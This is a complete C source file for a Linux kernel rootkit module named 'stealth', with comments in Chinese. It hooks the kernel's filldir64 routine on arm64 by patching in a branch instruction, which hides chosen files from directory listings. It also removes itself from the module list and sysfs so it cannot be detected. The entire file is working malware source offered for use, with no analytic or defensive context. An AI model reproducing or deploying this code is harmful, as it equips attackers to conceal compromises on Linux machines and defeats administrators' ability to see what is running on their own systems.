// stealth.c —— 内核级隐藏模块
// 能力：模块自隐藏 / 文件隐藏 / 运行时可配置
// 设计原则：每一步失败都降级，不崩内核
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/fs.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/utsrelease.h>

#define MAX_HIDE 16

static char *hide_names = "stealth,linyu";
module_param(hide_names, charp, 0644);
MODULE_PARM_DESC(hide_names, "逗号分隔的要隐藏的名字");

static bool strict = true;
module_param(strict, bool, 0644);
MODULE_PARM_DESC(strict, "true=核心功能失败就拒绝加载（默认）");

static char *hide_list[MAX_HIDE];
static int hide_count;

/* 用 kprobe 查符号地址（绕开 kallsyms_lookup_name 不导出） */
static unsigned long ksym(const char *name)
{
    struct kprobe kp;
    unsigned long addr = 0;
    memset(&kp, 0, sizeof(kp));
    kp.symbol_name = name;
    if (register_kprobe(&kp) == 0) {
        addr = (unsigned long)kp.addr;
        unregister_kprobe(&kp);
    }
    return addr;
}

static bool should_hide(const char *name, int len)
{
    int i;
    for (i = 0; i < hide_count; i++) {
        int l = strlen(hide_list[i]);
        if (l == len && memcmp(name, hide_list[i], l) == 0)
            return true;
    }
    return false;
}

/* filldir64 原型 */
typedef int (*filldir64_fn)(struct dir_context *, const char *, int,
                            loff_t, u64, unsigned);
static filldir64_fn orig_filldir64;

static int my_filldir64(struct dir_context *ctx, const char *name, int namlen,
                        loff_t offset, u64 ino, unsigned d_type)
{
    if (should_hide(name, namlen))
        return 0;
    return orig_filldir64(ctx, name, namlen, offset, ino, d_type);
}

/* 用内核官方 patch 接口改指令 */
typedef int (*patch_fn_t)(void *, const void *, int);
static patch_fn_t do_patch;
static void *filldir_addr;
static u32 saved_insn;
static bool hooked;
static bool self_hidden;
static char status_buf[256];

static int install_filldir_hook(void)
{
    long delta;
    u32 br;

    filldir_addr = (void *)ksym("filldir64");
    if (!filldir_addr) {
        pr_err("stealth: [FAIL] filldir64 未找到 —— 文件隐藏不可用\n");
        return -ENOENT;
    }

    do_patch = (patch_fn_t)ksym("aarch64_insn_patch_text_nosync");
    if (!do_patch) {
        pr_err("stealth: [FAIL] patch 接口未找到 —— 文件隐藏不可用\n");
        return -ENOENT;
    }

    delta = (long)my_filldir64 - (long)filldir_addr;
    if (delta > 0x07FFFFFC || delta < -0x08000000) {
        pr_err("stealth: [FAIL] 跳转距离超限 %ld —— 文件隐藏不可用\n", delta);
        return -ERANGE;
    }

    orig_filldir64 = (filldir64_fn)filldir_addr;
    saved_insn = *(u32 *)filldir_addr;
    br = 0x14000000u | (((u32)(delta >> 2)) & 0x03FFFFFFu);

    if (do_patch(filldir_addr, &br, 1) != 0) {
        pr_err("stealth: [FAIL] patch 失败 —— 文件隐藏不可用\n");
        return -EIO;
    }
    hooked = true;
    pr_info("stealth: [OK] filldir64 hook @%px\n", filldir_addr);
    return 0;
}

static void remove_filldir_hook(void)
{
    if (hooked && do_patch && filldir_addr) {
        do_patch(filldir_addr, &saved_insn, 1);
        hooked = false;
        pr_info("stealth: filldir64 hook 已卸\n");
    }
}

/* 模块自隐藏：从 /proc/modules 和 /sys/module 摘掉 */

static void hide_self(void)
{
    if (self_hidden)
        return;
    list_del(&THIS_MODULE->list);
    kobject_del(&THIS_MODULE->mkobj.kobj);
    self_hidden = true;
    pr_info("stealth: 模块已自隐藏\n");
}

static int __init stealth_init(void)
{
    char *p, *tok;
    int i, ret;

    pr_info("stealth: 初始化，目标内核 %s\n", UTS_RELEASE);

    /* 解析名字列表 */
    p = kstrdup(hide_names, GFP_KERNEL);
    if (!p)
        return -ENOMEM;
    hide_count = 0;
    while ((tok = strsep(&p, ",")) != NULL && hide_count < MAX_HIDE) {
        if (*tok)
            hide_list[hide_count++] = kstrdup(tok, GFP_KERNEL);
    }
    pr_info("stealth: 隐藏列表 %d 项\n", hide_count);
    for (i = 0; i < hide_count; i++)
        pr_info("stealth:   [%d] %s\n", i, hide_list[i]);

    ret = install_filldir_hook();
    if (ret && strict) {
        pr_err("stealth: [ABORT] 核心功能失败且 strict=true，拒绝加载\n");
        return ret;
    }

    hide_self();

    /* 汇总状态 */
    snprintf(status_buf, sizeof(status_buf),
             "filldir_hook=%s self_hidden=%s strict=%s",
             hooked ? "ok" : "FAILED",
             self_hidden ? "ok" : "FAILED",
             strict ? "on" : "off");
    pr_info("stealth: 状态 %s\n", status_buf);
    if (!hooked)
        pr_err("stealth: 警告 —— 文件隐藏未生效，只有模块隐藏\n");
    return 0;
}

static void __exit stealth_exit(void)
{
    int i;
    remove_filldir_hook();
    for (i = 0; i < hide_count; i++)
        kfree(hide_list[i]);
    pr_info("stealth: 退出\n");
}

module_init(stealth_init);
module_exit(stealth_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("local");
MODULE_DESCRIPTION("kernel level stealth module");
MODULE_VERSION("1.0");